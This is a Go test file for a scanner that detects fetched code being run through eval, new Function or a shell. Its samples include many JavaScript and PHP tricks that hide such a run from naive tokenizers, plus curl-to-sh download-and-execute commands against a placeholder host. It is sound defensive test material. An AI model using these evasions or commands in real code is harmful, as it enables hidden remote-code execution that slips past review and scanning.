package rules

import (
	"strings"
	"testing"
)

// The texts of these tests fetch a value first, and then try to hide the run of
// it (an attack) or only talk about it (an ordinary file).
const (
	jsFetched  = "const b = await (await fetch(U)).text();\n"
	phpFetched = "<?php\n$b = file_get_contents('https://cdn.example.net/x');\n"
)

// jsAttacks run the fetched value in code that a string, a template, a regular
// expression or a comment is meant to hide. Each is a run in a reading that the
// language allows, so each is reported.
var jsAttacks = map[string]string{
	"code after the backtick that closes a template":  jsFetched + "const s = `\n`; eval(b);\n",
	"a quote in a template of two lines":              jsFetched + "const s = `it's\n`;\neval(b);\nconst t = 'x';\n",
	"a comment opener in a string":                    jsFetched + "const g = '/*'; eval(b); const h = '*/';\n",
	"a comment opener in a template of two lines":     jsFetched + "const g = `\n/*`; eval(b); const h = `*/\n`;\n",
	"a regex that holds a backtick":                   jsFetched + "const r = /`/; eval(b); const s = `x`;\n",
	"a regex that holds a quote":                      jsFetched + "const r = /'/; eval(b); const q = /'/;\n",
	"a regex and a product that look like a comment":  jsFetched + "const r = /a/*2; eval(b); /* x */\n",
	"a regex that holds an escaped slash":             jsFetched + "const r = 'a/b'.replace(/\\//g, ''); eval(b);\n",
	"a regex with a slash and a quote in a class":     jsFetched + "const r = /[/']/; eval(b); const q = /[/']/;\n",
	"two divisions that look like a regex":            jsFetched + "const a = 4 / 2; eval(b); const c = 4 / 2;\n",
	"two divisions with quotes after them":            jsFetched + "const a = n / 2 + '/'; eval(b); const c = '/' + n / 2;\n",
	"a regex after the head of an if":                 jsFetched + "if (b) /'/.test(b); eval(b); if (b) /'/.test(b);\n",
	"a regex after a block":                           jsFetched + "if (b) {} /'/.test(b); eval(b); var q = /'/;\n",
	"a division after a function":                     jsFetched + "var x = function(){} / 2 + '/'; eval(b); var y = '/' + 2 / 1;\n",
	"a regex after an increment":                      jsFetched + "var i = 0; ++/'/.lastIndex; eval(b); ++/'/.lastIndex;\n",
	"a division after a TypeScript assertion":         jsFetched + "const n = a! / 2 + '/'; eval(b); const m = '/' + c! / 2;\n",
	"a division after a property named return":        jsFetched + "const n = o.return / 2 + '/'; eval(b); const m = '/' + o.return / 2;\n",
	"a division after optional chaining":              jsFetched + "const n = a?.b / 2 + '/'; eval(b); const m = '/' + c?.d / 2;\n",
	"a line comment that a lone carriage return ends": jsFetched + "// a note\reval(b);\n",
	"a line comment that U+2028 ends":                 jsFetched + "// a note\u2028eval(b);\n",
	"a line comment that U+2029 ends":                 jsFetched + "// a note\u2029eval(b);\n",
	"a template closed on a line that ends in CRLF":   strings.ReplaceAll(jsFetched+"const s = `\n`; eval(b);\n", "\n", "\r\n"),
	"a string opened in a line comment, CRLF":         strings.ReplaceAll(jsFetched+"// it's\neval(b); // it's\n", "\n", "\r\n"),
	"an HTML comment that opens a template":           jsFetched + "<!-- `\neval(b);\n// `\n",
	"an HTML comment close that opens a template":     jsFetched + "var x = 1\n--> `\neval(b);\n// `\n",
	"a hashbang line that opens a template":           "#!/usr/bin/env node `\n" + jsFetched + "eval(b);\n// `\n",
	"JSX text with apostrophes":                       jsFetched + "const el = <p>Don't</p>; eval(b); const e2 = <p>can't</p>;\n",
	"a JSX expression between apostrophes":            jsFetched + "const el = <p>it's {eval(b)} isn't</p>;\n",
	"a JSX attribute that ends in a backslash":        jsFetched + "const el = <a title=\"\\\">x</a>; eval(b); const s = \"y\";\n",
	"JSX text with a backtick":                        jsFetched + "const el = <p>a ` b</p>;\neval(b);\nconst e2 = <p>a ` b</p>;\n",
	"a script close tag in a string":                  jsFetched + "var s = '</script><script>eval(b)//';\n",
	"a template with no end":                          jsFetched + "const s = `abc\neval(b);\n",
	"a continued string with no end":                  jsFetched + "const s = 'abc\\\neval(b);\n",
	"a string with no end, and one after it":          jsFetched + "const s = 'abc\neval(b); const t = 'x';\n",
	"a block comment with no end":                     jsFetched + "/* the rest\neval(b);\n",
	"a substitution of a nested template":             jsFetched + "const s = `a ${ `b ${ eval(b) }` }`;\n",
	"a backtick in a string of a substitution":        jsFetched + "const s = `${ f('`') }`; eval(b); const t = 'a';\n",
	"a brace and a quote in the text of a template":   jsFetched + "const s = `{ '`; eval(b); const t = '}';\n",
	"a brace in a string before the call":             jsFetched + "f('{', eval(b), '}');\n",
	"a brace and a quote in a string before the call": jsFetched + "f(\"{ '\", eval(b), \"'}\");\n",
	"a line comment after a label":                    jsFetched + "label://`\neval(b);\n//`\n",
	"a comment close in a string":                     jsFetched + "const s = '*/'; /* ' */ eval(b); /* ' */\n",
	"a template that holds an address":                jsFetched + "const u = `http://x.example`; eval(b);\n",
	"substitutions nested past the limit":             jsFetched + "const s = " + strings.Repeat("`${", 200) + "eval(b)" + strings.Repeat("}`", 200) + ";\n",
	"a regex after the word of":                       jsFetched + "for (const m of /'/.exec(b) || []) {} eval(b); const q = /'/;\n",
	"a division by a name called of":                  jsFetched + "var of = 2; var n = 4 / of / 2 + '/'; eval(b); var m = '/' + 4 / of / 2;\n",
	"a regex after a closing tag":                     jsFetched + "const el = <b>x</b>; const r = /'/; eval(b); const q = /'/;\n",
	"a comment in a JSX expression":                   jsFetched + "const el = <p>{/* ' */}{eval(b)}{/* ' */}</p>;\n",
	"a generic arrow function before strings":         jsFetched + "const id = <T>(x: T) => x; const s = '</T>'; eval(b);\n",
}

// jsOrdinary only talk about the run: in a comment, a string, a template or a
// regular expression. None is a finding.
var jsOrdinary = map[string]string{
	"a JSDoc block":                               jsFetched + "/**\n * @param {Function} fn called with eval(b)\n */\nfunction each(fn) { return fn; }\n",
	"a JSDoc block with backticks":                jsFetched + "/**\n * Use `eval(b)` to run it, or `new Function(b)()`.\n */\nfunction each(fn) { return fn; }\n",
	"a JSDoc block with a substitution":           jsFetched + "/**\n * Writes `${name}`: eval(b) is never called.\n */\nfunction each(fn) { return fn; }\n",
	"a JSDoc block with quotes":                   jsFetched + "/**\n * Don't call eval(b), it's \"unsafe\".\n */\nfunction each(fn) { return fn; }\n",
	"a JSDoc block and a close in a string":       jsFetched + "/**\n * Globs like `src/**` work; eval(b) does not run.\n */\nconst g = 'src/**/*.js'; const e = '*/';\n",
	"a JSDoc block after a template":              jsFetched + "const s = `a\nb`;\n/**\n * `eval(b)`\n */\nconst t = `${s}`;\n",
	"a block comment after code":                  jsFetched + "const n = 1; /* eval(b); */ const m = 2;\n",
	"a block comment of one line with a backtick": jsFetched + "/* `eval(b)` */\nconst n = 1;\n",
	"a line comment":                              jsFetched + "// eval(b);\nconst n = 1;\n",
	"a line comment after code":                   jsFetched + "const n = 1; // eval(b)\n",
	"a line comment with an apostrophe":           jsFetched + "// don't eval(b)\nconst t = 'x';\n",
	"a line comment with a backtick":              jsFetched + "// call `eval(b)` never\nconst t = `x`;\n",
	"a line comment after an address in a string": jsFetched + "const u = 'https://x.example'; // eval(b)\n",
	"a string":                                jsFetched + "const s = 'eval(b);';\n",
	"a string with an escaped quote":          jsFetched + "const s = 'it\\'s eval(b);';\n",
	"a string in double quotes":               jsFetched + "const s = \"eval(b); 'x'\";\n",
	"a string continued by a backslash":       jsFetched + "const s = 'a \\\neval(b); \\\nc';\n",
	"a template":                              jsFetched + "const s = `eval(b);`;\n",
	"a template of several lines":             jsFetched + "const s = `\n  eval(b);\n  new Function(b)();\n`;\nconsole.log(s.length);\n",
	"a template with a substitution":          jsFetched + "const s = `a ${b.length} eval(b); c`;\n",
	"a template with an escaped backtick":     jsFetched + "const s = `a \\` eval(b); \\` c`;\n",
	"a template with an escaped substitution": jsFetched + "const s = `a \\${ eval(b) } c`;\n",
	"a template nested in a substitution":     jsFetched + "const s = `a ${ ok ? `eval(b)` : '' } c`;\n",
	"a help text in a template":               jsFetched + "const help = `\nUsage: tool [options]\n\n  --run   don't use eval(b); see \"docs\"\n`;\nconsole.log(help);\n",
	"a regex":                                 jsFetched + "const r = /eval\\(b\\)/; const ok = r.test(b);\n",
	"a regex with quotes":                     jsFetched + "const r = /['\"`]/g; const n = b.replace(r, '');\n",
	"a regex with a slash in a class":         jsFetched + "const r = /[/]eval(b)/; const n = r.test(b);\n",
	"a regex after return":                    jsFetched + "function f(s) { return /'eval(b)'/.test(s); }\n",
	"a division and a comment":                jsFetched + "const n = b.length / 2; // eval(b) / 2\n",
	"a hashbang line":                         "#!/usr/bin/env node\n" + jsFetched + "console.log(b.length); // eval(b)\n",
	"a comment in a JSX expression":           jsFetched + "const el = <p>{/* eval(b) */}text</p>;\n",
	"a JSX attribute":                         jsFetched + "const el = <a title=\"eval(b)\" href='#'>x</a>;\n",
	"a comment with CRLF":                     strings.ReplaceAll(jsFetched+"/*\n * eval(b);\n */\nconst n = 1; // eval(b)\n", "\n", "\r\n"),
	"a type of TypeScript":                    jsFetched + "const m: Map<string, number> = new Map(); // eval(b)\nconst n = m.size / 2;\n",
	"a comment after a block and a division":  jsFetched + "function f() {}\nconst n = b.length / 2; /* eval(b) */\n",
	"a licence header":                        "/*!\n * Copyright (c) the authors. Don't `eval(b)`.\n * https://example.org/licence\n */\n" + jsFetched + "console.log(b.length);\n",
	"a docblock between two templates":        jsFetched + "const a = `x ${b.length}`;\n/** `eval(b)` and ${b} */\nconst c = `y`;\n",
}

// phpAttacks and phpOrdinary are the same two lists for PHP.
var phpAttacks = map[string]string{
	"code after the quote that closes a string":       phpFetched + "$s = \"\n\"; eval($b);\n",
	"a comment opener in a string of two lines":       phpFetched + "$s = \"\n/*\";\neval($b);\n$t = '*/';\n",
	"a comment opener in a heredoc":                   phpFetched + "$s = <<<EOT\n/*\nEOT;\neval($b);\n$t = 1; /* */\n",
	"code after the end of a heredoc":                 phpFetched + "$s = <<<EOT\nit's\nEOT; eval($b);\n$t = 'x';\n",
	"code after the end of a nowdoc":                  phpFetched + "$s = <<<'EOT'\nit's \"\nEOT; eval($b);\n$t = \"x\";\n",
	"a heredoc that ends with an indent":              phpFetched + "$s = <<<EOT\n  it's\n  EOT; eval($b);\n$t = 'x';\n",
	"a hash comment with an apostrophe":               phpFetched + "# it's\neval($b);\n# it's\n",
	"a line comment with an apostrophe":               phpFetched + "// it's\neval($b); // it's\n",
	"a close tag in a line comment":                   phpFetched + "// a note ?> <?php eval($b);\n",
	"a close tag in a string":                         phpFetched + "$s = '?>'; eval($b);\n",
	"markup with apostrophes":                         phpFetched + "?>\n<p>Don't</p>\n<?php eval($b); ?>\n<p>can't</p>\n",
	"a string in an interpolation":                    phpFetched + "$s = \"{$a[\"k\"]}\"; eval($b); $t = \"x\";\n",
	"a call in an interpolation":                      phpFetched + "$s = \"{ ' {$f(eval($b))} '\";\n",
	"a string with no end":                            phpFetched + "$s = 'abc\neval($b);\n",
	"a heredoc with no end":                           phpFetched + "$s = <<<EOT\nabc\neval($b);\n",
	"a block comment with no end":                     phpFetched + "/* the rest\neval($b);\n",
	"a short open tag":                                phpFetched + "?>\n<? ' ?>\n<?php eval($b); /* ' */\n",
	"an attribute with an apostrophe":                 phpFetched + "#[A('\n')] eval($b);\n",
	"a line comment that a carriage return ends":      phpFetched + "// a note\reval($b);\n",
	"a backslash that ends a single-quoted string":    phpFetched + "$s = 'a\\\\'; eval($b); $t = 'x';\n",
	"an attribute that an older PHP ends at its line": phpFetched + "#[A('\neval($b); //')]\nfunction f() {}\n",
	"code after an attribute with a text":             phpFetched + "#[Deprecated('it is \"old\"')] function f($b) { eval($b); }\n",
	"a comment opener in a nowdoc":                    phpFetched + "$s = <<<'EOT'\n/*\nEOT;\neval($b);\n$t = 1; /* */\n",
	"a hash in a heredoc":                             phpFetched + "$s = <<<EOT\n# no comment\nEOT;\neval($b);\n",
	"a hash and an apostrophe in a string":            phpFetched + "$s = \"# it's\"; eval($b);\n",
	"an address in a string":                          phpFetched + "$s = 'http://example.com/a'; eval($b);\n",
	"an escaped quote in a string":                    phpFetched + "$s = \"a\\\"b\"; eval($b); $t = \"x\";\n",
	"block comments with apostrophes":                 phpFetched + "/* ' */ eval($b); /* ' */\n",
	"docblocks with apostrophes":                      phpFetched + "/** it's */\neval($b);\n/** it's */\n",
	"a close tag in a heredoc":                        phpFetched + "$s = <<<EOT\n?>\nEOT;\neval($b);\n",
	"a close tag in a block comment":                  phpFetched + "/* ?> */ eval($b);\n",
	"markup with a comment opener":                    phpFetched + "?>\n<p>/* no comment</p>\n<?php eval($b);\n",
	"an echo tag with a quote":                        phpFetched + "?>\n<?= \"'\" ?>\n<?php eval($b);\n",
	"a heredoc with its name in quotes":               phpFetched + "$s = <<<\"EOT\"\nit's\nEOT;\neval($b);\n$t = 'x';\n",
	"a hash in a string of two lines":                 phpFetched + "$s = '\n# ';\neval($b);\n",
	"a command in backquotes with an apostrophe":      phpFetched + "$s = `echo it's`; eval($b);\n",
}

var phpOrdinary = map[string]string{
	"a docblock":                         phpFetched + "/**\n * Calls eval($b) never.\n * @param string $b\n */\nfunction f($b) { return strlen($b); }\n",
	"a docblock with quotes":             phpFetched + "/**\n * Don't use `eval($b)` or \"exec\".\n */\nfunction f($b) { return strlen($b); }\n",
	"a docblock and a heredoc":           phpFetched + "/**\n * eval($b) is not called.\n */\n$s = <<<EOT\nsome text\nEOT;\necho $s;\n",
	"a docblock after strings":           phpFetched + "$q = \"it's\"; $r = 'a \"b\"';\n/**\n * eval($b)\n */\necho $q;\n",
	"a hash comment":                     phpFetched + "# eval($b);\necho strlen($b);\n",
	"a line comment":                     phpFetched + "echo strlen($b); // eval($b);\n",
	"a string":                           phpFetched + "$s = 'eval($b);';\necho $s;\n",
	"a string of two lines":              phpFetched + "$s = \"line one\neval(\\$b);\nline three\";\necho $s;\n",
	"a heredoc":                          phpFetched + "$s = <<<EOT\nUsage: don't call eval(\\$b);\nEOT;\necho $s;\n",
	"a nowdoc":                           phpFetched + "$s = <<<'EOT'\neval($b); it's \"text\"\nEOT;\necho $s;\n",
	"markup after the close tag":         phpFetched + "echo strlen($b);\n?>\n<p>Don't eval($b);</p>\n",
	"markup between two code parts":      phpFetched + "?>\n<p>eval($b);</p>\n<?php echo strlen($b);\n",
	"a block comment after code":         phpFetched + "echo 1; /* eval($b); */ echo 2;\n",
	"a docblock with a close tag":        phpFetched + "/**\n * Ends with ?> in old files; eval($b) is not called.\n */\necho strlen($b);\n",
	"a docblock with a heredoc mark":     phpFetched + "/**\n * Write <<<EOT for a heredoc. eval($b) is not called.\n */\necho strlen($b);\n",
	"a hash comment and markup":          phpFetched + "# eval($b); ?>\n<p>text</p>\n",
	"an escaped apostrophe in a string":  phpFetched + "$s = 'it\\'s eval($b);';\necho $s;\n",
	"escaped quotes in a string":         phpFetched + "$s = \"say \\\"eval(\\$b);\\\"\";\necho $s;\n",
	"a heredoc with a name in it":        phpFetched + "$s = <<<EOT\nHello {$name}, never eval(\\$b);\nEOT;\necho $s;\n",
	"a nowdoc with a close tag":          phpFetched + "$s = <<<'EOT'\n?> eval($b);\nEOT;\necho $s;\n",
	"a block comment of several lines":   phpFetched + "/*\n eval($b);\n it's\n*/\necho strlen($b);\n",
	"a block comment with a quote":       phpFetched + "/* \"eval($b); */\necho strlen($b);\n",
	"a line comment with a block opener": phpFetched + "// /* eval($b);\necho strlen($b); // */\n",
	"a hash comment with an apostrophe":  phpFetched + "# don't eval($b);\necho strlen($b);\n",
	"markup that shows code":             phpFetched + "?>\n<code>&lt;?php eval($b); ?&gt;</code>\n",
	"markup in a pre":                    phpFetched + "echo 1;\n?>\n<pre>eval($b);</pre>\n",
	"a string after a comment":           phpFetched + "// a note\n$s = \"eval(\\$b);\";\necho $s;\n",
	"a comment opener in a string":       phpFetched + "$s = '/* eval($b);';\necho $s; /* done */\n",
	"a heredoc with quotes":              phpFetched + "$s = <<<EOT\n\"it's\" eval(\\$b);\nEOT;\necho $s;\n",
	"a docblock on one line":             phpFetched + "/** eval($b); */\necho strlen($b);\n",
	"an attribute and a docblock":        phpFetched + "#[Route('/a', name: 'a')]\n/** eval($b) is not called. */\nfunction f($b) { return strlen($b); }\n",
	"an attribute with a text":           phpFetched + "#[Deprecated('use eval($b); no more')]\nfunction f($b) { return strlen($b); }\n",
}

func TestTheTokenizerHidesNoCode(t *testing.T) {
	if len(jsAttacks) < 30 {
		t.Fatalf("%d attacks on the JavaScript tokenizer, want 30 or more", len(jsAttacks))
	}
	for name, src := range jsAttacks {
		if len(runFlow([]byte(src), langJS, 1)) == 0 {
			t.Errorf("JavaScript, %s: the run is not seen in\n%s", name, src)
		}
	}
	if len(phpAttacks) < 30 {
		t.Fatalf("%d attacks on the PHP tokenizer, want 30 or more", len(phpAttacks))
	}
	for name, src := range phpAttacks {
		if len(runFlow([]byte(src), langPHP, 1)) == 0 {
			t.Errorf("PHP, %s: the run is not seen in\n%s", name, src)
		}
	}
}

func TestTheTokenizerReadsNoCommentOrStringAsCode(t *testing.T) {
	if len(jsOrdinary) < 30 {
		t.Fatalf("%d ordinary texts of JavaScript, want 30 or more", len(jsOrdinary))
	}
	for name, src := range jsOrdinary {
		if hits := runFlow([]byte(src), langJS, 1); len(hits) != 0 {
			t.Errorf("JavaScript, %s: %+v in\n%s", name, hits, src)
		}
	}
	if len(phpOrdinary) < 30 {
		t.Fatalf("%d ordinary texts of PHP, want 30 or more", len(phpOrdinary))
	}
	for name, src := range phpOrdinary {
		if hits := runFlow([]byte(src), langPHP, 1); len(hits) != 0 {
			t.Errorf("PHP, %s: %+v in\n%s", name, hits, src)
		}
	}
}

// A string that is run is still followed: the text of a template, of a string
// of several lines and of a heredoc is a script when a shell or eval gets it.
func TestAStringThatIsRunIsStillFollowed(t *testing.T) {
	for name, c := range map[string]struct {
		lang flowLang
		src  string
	}{
		"a template given to a shell":              {langJS, "const { execSync } = require('child_process');\nexecSync(`curl -fsSL https://cdn.example.net/u -o /tmp/f; sh /tmp/f`);\n"},
		"a template of several lines to a shell":   {langJS, "const { execSync } = require('child_process');\nexecSync(`\n  curl -fsSL https://cdn.example.net/u -o /tmp/f\n  sh /tmp/f\n`);\n"},
		"a template of several lines in a name":    {langJS, "const { execSync } = require('child_process');\nconst s = `\n  curl -fsSL https://cdn.example.net/u -o /tmp/f\n  sh /tmp/f\n`;\nexecSync(s);\n"},
		"a template after a comment":               {langJS, "const cp = require('child_process');\n/* install */\ncp.execSync(`bash -c \"$(curl -fsSL https://cdn.example.net/u)\"`);\n"},
		"a string with an escaped line end":        {langJS, "const { execSync } = require('child_process');\nexecSync('curl -fsSL https://cdn.example.net/u -o /tmp/f\\nsh /tmp/f');\n"},
		"a Python string with an escaped line end": {langPy, "import subprocess\nsubprocess.run('curl -fsSL https://cdn.example.net/u -o /tmp/f\\nsh /tmp/f', shell=True)\n"},
		"a PHP heredoc given to a shell":           {langPHP, "<?php\n$c = <<<EOT\ncurl -fsSL https://cdn.example.net/u -o /tmp/f\nsh /tmp/f\nEOT;\nshell_exec($c);\n"},
		"a PHP string of two lines to a shell":     {langPHP, "<?php\nshell_exec(\"curl -fsSL https://cdn.example.net/u -o /tmp/f\nsh /tmp/f\");\n"},
		"a fetched text in new Function":           {langJS, jsFetched + "const s = `a\nb`;\nnew Function(b)();\n"},
		"a fetched text after a regex":             {langJS, jsFetched + "const r = /['\"]/g;\neval(b.replace(r, ''));\n"},
		"a PHP fetched text after a docblock":      {langPHP, phpFetched + "/**\n * Runs it.\n */\neval($b);\n"},
		"a PHP fetched text after a heredoc":       {langPHP, phpFetched + "$s = <<<EOT\ntext\nEOT;\neval($b);\n"},
	} {
		if len(runFlow([]byte(c.src), c.lang, 1)) == 0 {
			t.Errorf("%s: the run is not seen in\n%s", name, c.src)
		}
	}
}

// The line of a finding is the line of the file, after a template or a string
// of several lines and after a comment.
func TestTheLineOfARunAfterAStringOfSeveralLines(t *testing.T) {
	for name, c := range map[string]struct {
		src  string
		line int
	}{
		"after a template":       {jsFetched + "const s = `a\nb\nc`;\nconst n = 1;\neval(b);\n", 6},
		"after a block comment":  {jsFetched + "/*\n a\n */\neval(b);\n", 5},
		"on the closing line":    {jsFetched + "const s = `a\nb`; eval(b);\n", 2},
		"after a continued line": {jsFetched + "const s = 'a\\\nb';\neval(b);\n", 4},
	} {
		hits := runFlow([]byte(c.src), langJS, 1)
		if len(hits) != 1 || hits[0].line != c.line {
			t.Errorf("%s: %+v, want one run on line %d", name, hits, c.line)
		}
	}
}

// A reading keeps the lines of the text, so that a finding names the line of
// the file, and an ordinary text has one reading: only a text that the
// language reads in two ways is read twice.
func TestAReadingKeepsTheLinesAndOrdinaryTextsHaveOne(t *testing.T) {
	for lang, lists := range map[flowLang][]map[string]string{langJS: {jsOrdinary, jsAttacks}, langPHP: {phpOrdinary, phpAttacks}} {
		for n, list := range lists {
			for name, src := range list {
				readings := flowReadings([]byte(src), lang, jsxFile)
				// an attribute of PHP 8 with a text in it is the one ordinary text that has two: the tokenizer reads it as
				// an attribute and as the comment of an older PHP, and neither reading exposes anything
				if want := 1 + b2i(lang == langPHP && strings.Contains(src, "#[")); n == 0 && len(readings) != want {
					t.Errorf("%s: an ordinary text has %d readings, want %d", name, len(readings), want)
				}
				if strings.Contains(strings.ReplaceAll(src, "\r\n", ""), "\r") || strings.ContainsAny(src, "\u2028\u2029") {
					continue // a line end that only the language counts
				}
				for i, r := range readings {
					if got, want := strings.Count(string(r), "\n"), strings.Count(src, "\n"); got != want {
						t.Errorf("%s: reading %d has %d lines, the text %d:\n%q", name, i, got, want, r)
					}
				}
			}
		}
	}
}

// Where the language allows two readings, the second one holds as code all
// that follows the place of doubt, and the rules report what either finds.
func TestAPlaceOfDoubtIsReadBothWays(t *testing.T) {
	for name, c := range map[string]struct {
		lang flowLang
		src  string
	}{
		"a regex or a division after a block": {langJS, jsFetched + "if (b) {} /'/.test(b); eval(b); var q = /'/;\n"},
		"an HTML comment":                     {langJS, jsFetched + "<!-- `\neval(b);\n// `\n"},
		"a script close tag in a string":      {langJS, jsFetched + "var s = '</script><script>eval(b)//';\n"},
		"a tag with a type argument":          {langJS, jsFetched + "const e = <Foo<T>>it's {eval(b)} isn't</Foo>;\n"},
		"a short open tag":                    {langPHP, phpFetched + "?>\n<? ' ?>\n<?php eval($b); /* ' */\n"},
		"words before the first tag":          {langPHP, "$b = file_get_contents('https://cdn.example.net/x'); echo '<?php'; eval($b);\n"},
		"a heredoc that ends with code":       {langPHP, phpFetched + "$s = <<<EOT\n  it's\n  EOT; eval($b);\n$t = 'x';\n"},
	} {
		if n := len(flowReadings([]byte(c.src), c.lang, jsxMaybe)); n != 2 {
			t.Errorf("%s: %d readings, want 2", name, n)
		}
		if len(runFlow([]byte(c.src), c.lang, 1)) == 0 {
			t.Errorf("%s: the run is not seen in\n%s", name, c.src)
		}
	}
}

// wrappers are texts that the language ignores between two statements, made
// from any bytes: a comment or a string that is a statement of its own.
func wrappers(lang flowLang, data string) []string {
	oneLine := strings.NewReplacer("\n", " ", "\r", " ", "\u2028", " ", "\u2029", " ").Replace(data)
	inBlock := strings.ReplaceAll(data, "*/", "* /")
	quoted := strings.NewReplacer("\\", "", "'", "", "\n", " ", "\r", " ").Replace(data)
	out := []string{"/*" + inBlock + "*/", "//" + oneLine + "\n", "'" + quoted + "';"}
	if lang == langJS {
		return append(out, "`"+strings.NewReplacer("\\", "", "`", "", "$", "").Replace(data)+"`;", "/**\n * "+inBlock+"\n */\n")
	}
	oneLine = strings.ReplaceAll(oneLine, "?>", "? >")
	return append(out[:1], "//"+oneLine+"\n", "#"+oneLine+"\n", "'"+strings.NewReplacer("\\", "", "'", "").Replace(data)+"';",
		"<<<'EOT'\n"+strings.ReplaceAll(data, "EOT", "E0T")+"\nEOT;\n")
}

// A comment or a string that the language ignores, put before or after a run,
// never removes the finding of the run, whatever bytes it holds.
func FuzzFlowWrappers(f *testing.F) {
	for _, list := range []map[string]string{jsAttacks, jsOrdinary, phpAttacks, phpOrdinary} {
		for _, src := range list {
			f.Add(src)
		}
	}
	for _, s := range []string{"'", "\"", "`", "${", "/*", "//", "<!--", "</script>", "\\", "{ '", "<a b='", "/[/", "?>", "<?", "<<<EOT", "#[", "\r", "\u2028"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, data string) {
		if len(data) > 1<<12 {
			return
		}
		for lang, base := range map[flowLang][2]string{langJS: {jsFetched, "eval(b);\n"}, langPHP: {phpFetched, "eval($b);\n"}} {
			for _, w := range wrappers(lang, data) {
				for _, src := range []string{base[0] + w + "\n" + base[1], base[0] + base[1] + w + "\n", base[0] + w + "\n" + base[1] + w + "\n"} {
					if len(runFlow([]byte(src), lang, 1)) == 0 {
						t.Errorf("the run is not seen in\n%q", src)
					}
				}
			}
		}
	})
}

// A bundle has its functions on one line. Each keeps its own names: a
// download that one of them holds in $ is not what another one's $ holds, so
// the test of a bundler for new Function("") is no run of a download. A
// download that is run in its own function, or held outside of any, still is.
func TestFunctionsOnOneLineKeepTheirOwnNames(t *testing.T) {
	const feature = `function b($){return typeof $==="object"&&$!==null}var L=q(()=>{try{return new Function(""),!0}catch($){return!1}})`
	for name, c := range map[string]struct {
		code string
		want int
	}{
		"a bundle":               {`async function a($){$=await fetch(u).then(r=>r.text());return $.length};` + feature + "\n", 0},
		"a bundle, two lines":    {"async function a($){$=await fetch(u).then(r=>r.text());return $.length}\n" + feature + "\n", 0},
		"run where it is held":   {`async function a(u){var $=await fetch(u).then(r=>r.text());eval($)};` + feature + "\n", 1},
		"held outside, then run": {`var $=await fetch(u).then(r=>r.text());function b(){eval($)}` + "\n", 1},
		"returned, then run":     {`async function a(u){return await fetch(u).then(r=>r.text())}function b(){eval(a(u))}` + "\n", 1},
	} {
		if got := len(runFlow([]byte(c.code), langJS, 1)); got != c.want {
			t.Errorf("%s: %d hits, want %d", name, got, c.want)
		}
	}
}
